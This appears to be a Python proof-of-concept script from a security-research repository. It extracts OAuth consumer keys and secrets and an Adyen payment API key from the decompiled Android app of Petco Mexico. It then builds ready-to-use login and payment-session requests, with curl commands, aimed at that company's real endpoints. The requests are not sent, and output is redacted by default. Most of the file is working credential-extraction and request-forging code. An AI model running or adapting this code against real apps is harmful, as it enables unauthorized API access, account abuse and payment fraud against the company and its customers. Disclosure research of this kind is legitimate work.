#!/usr/bin/env python3
"""
PoC local (sin red) para los hallazgos de docs/08-login-tokens.md y
docs/09-flows-cart-payment.md: extrae credenciales embebidas en el APK de
Petco 1.43.3 y arma las peticiones HTTP que la app enviaría, sin enviarlas.

Entradas: rutas a los resultados de jadx que ya generaste localmente
(no incluidas en este repo).

Uso:
    python3 poc/extract_secrets.py \
        --strings-xml /ruta/res_out/resources/res/values/strings.xml \
        --sources-dir /ruta/out/sources/com/wallia/petco

Salida:
    - Resumen REDACTADO en pantalla.
    - poc/output/findings.json con los valores completos (gitignored).
"""
import argparse
import base64
import json
import os
import re
import sys
import xml.etree.ElementTree as ET

HERE = os.path.dirname(os.path.abspath(__file__))
OUTPUT_DIR = os.path.join(HERE, "output")


def redact(value, keep=3):
    if not value:
        return value
    if len(value) <= keep * 2:
        return "*" * len(value)
    return value[:keep] + "…" + "*" * 6 + "…" + value[-keep:]


def extract_oauth_secrets(strings_xml_path):
    """Lee strings.xml y extrae pares consumer_key_* / consumer_secret_*."""
    tree = ET.parse(strings_xml_path)
    root = tree.getroot()
    values = {}
    for s in root.findall("string"):
        name = s.get("name") or ""
        if name.startswith("consumer_key") or name.startswith("consumer_secret"):
            values[name] = (s.text or "").strip()
    return values


def pair_clients(values):
    """Empareja consumer_key_X con consumer_secret_X por sufijo de entorno."""
    pairs = []
    keys = {k[len("consumer_key_"):]: v for k, v in values.items() if k.startswith("consumer_key_")}
    secrets = {k[len("consumer_secret_"):]: v for k, v in values.items() if k.startswith("consumer_secret_")}
    for env, key in keys.items():
        secret = secrets.get(env)
        if secret:
            pairs.append({"env": env, "consumer_key": key, "consumer_secret": secret})
    return pairs


def build_password_grant_request(base_url, pair, username="usuario@ejemplo.com", password="********"):
    """Arma (sin enviar) la petición real de login (Resource Owner Password
    Credentials grant) que usa la app, con las credenciales de cliente
    extraídas del APK."""
    basic = base64.b64encode(f"{pair['consumer_key']}:{pair['consumer_secret']}".encode()).decode()
    return {
        "method": "POST",
        "url": f"{base_url}/authorizationserver/oauth/token",
        "headers": {
            "Authorization": f"Basic {basic}",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        "body": {
            "grant_type": "password",
            "username": username,
            "password": password,
        },
        "curl": (
            f"curl -X POST '{base_url}/authorizationserver/oauth/token' "
            f"-H 'Authorization: Basic {basic}' "
            f"--data-urlencode grant_type=password "
            f"--data-urlencode username={username} "
            f"--data-urlencode password={password}"
        ),
    }


ADYEN_KEY_RE = re.compile(r'"([A-Za-z0-9+/=_\\-]{60,})"')


def find_adyen_api_key(sources_dir):
    """Busca en FormasDePagoActivity.java la cadena larga pasada como
    x-api-key a la llamada v71/sessions (creación de sesión de pago Adyen)."""
    target = None
    for dirpath, _, files in os.walk(sources_dir):
        for fn in files:
            if fn == "FormasDePagoActivity.java":
                target = os.path.join(dirpath, fn)
                break
    if not target:
        return None
    text = open(target, encoding="utf-8", errors="ignore").read()
    idx = text.find("v71/sessions") if "v71/sessions" not in text else 0
    # Busca la llamada a .a3( que lleva el x-api-key como primer argumento
    m = re.search(r'\.a3\(\s*"([^"]{40,})"', text)
    if m:
        return {"file": target, "api_key": m.group(1)}
    return None


def build_adyen_session_request(api_key, merchant_ref="PETCO-POC-0000"):
    """Arma (sin enviar) la petición de creación de sesión de pago Adyen que
    usa la app en el flujo de Google Pay (ItemCarrito/FormasDePago)."""
    return {
        "method": "POST",
        "url": "https://checkout-test.adyen.com/v71/sessions",  # endpoint de prueba citado en el propio código
        "headers": {
            "x-api-key": api_key,
            "Content-Type": "application/json",
        },
        "body": {
            "merchantAccount": "<merchant_account_de_petco>",
            "amount": {"currency": "MXN", "value": 100},
            "reference": merchant_ref,
            "returnUrl": "my-app://adyen",
            "channel": "Android",
        },
        "curl": (
            "curl -X POST 'https://checkout-test.adyen.com/v71/sessions' "
            f"-H 'x-api-key: {api_key}' -H 'Content-Type: application/json' "
            "-d '{\"merchantAccount\":\"<merchant_account_de_petco>\",\"amount\":{\"currency\":\"MXN\",\"value\":100},"
            f"\"reference\":\"{merchant_ref}\",\"returnUrl\":\"my-app://adyen\",\"channel\":\"Android\"}}'"
        ),
    }


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--strings-xml", required=True, help="Ruta a res/values/strings.xml decompilado")
    ap.add_argument("--sources-dir", required=True, help="Ruta a out/sources/com/wallia/petco")
    ap.add_argument("--base-url", default="https://www.petco.com.mx", help="Base URL del OAuth server (no se llama)")
    ap.add_argument("--reveal", action="store_true", help="Muestra los valores completos en pantalla (por defecto, redactados)")
    args = ap.parse_args()

    os.makedirs(OUTPUT_DIR, exist_ok=True)
    findings = {"oauth_clients": [], "adyen": None, "requests_built": 0}

    oauth_values = extract_oauth_secrets(args.strings_xml)
    pairs = pair_clients(oauth_values)
    print(f"[+] {len(pairs)} pares consumer_key/consumer_secret encontrados en strings.xml")
    for pair in pairs:
        req = build_password_grant_request(args.base_url, pair)
        findings["oauth_clients"].append({"pair": pair, "request_built": req})
        findings["requests_built"] += 1
        shown_key = pair["consumer_key"] if args.reveal else redact(pair["consumer_key"])
        shown_secret = pair["consumer_secret"] if args.reveal else redact(pair["consumer_secret"])
        print(f"    - env={pair['env']:<20} consumer_key={shown_key:<20} consumer_secret={shown_secret}")
        print(f"      -> petición armada (NO enviada): POST {req['url']}")

    adyen = find_adyen_api_key(args.sources_dir)
    if adyen:
        req = build_adyen_session_request(adyen["api_key"])
        findings["adyen"] = {"source_file": adyen["file"], "api_key": adyen["api_key"], "request_built": req}
        findings["requests_built"] += 1
        shown = adyen["api_key"] if args.reveal else redact(adyen["api_key"], keep=6)
        print(f"\n[+] API key de Adyen encontrada en {os.path.basename(adyen['file'])}: {shown}")
        print(f"    -> petición armada (NO enviada): POST {req['url']}")
    else:
        print("\n[-] No se encontró la API key de Adyen (¿ruta de --sources-dir correcta?)")

    out_path = os.path.join(OUTPUT_DIR, "findings.json")
    with open(out_path, "w", encoding="utf-8") as f:
        json.dump(findings, f, indent=2, ensure_ascii=False)

    print(f"\n[=] {findings['requests_built']} peticiones armadas (ninguna enviada).")
    print(f"[=] Detalle completo (SIN redactar) guardado en: {out_path}")
    print("[=] Ese archivo está en .gitignore: no lo subas a ningún repositorio ni lo compartas.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
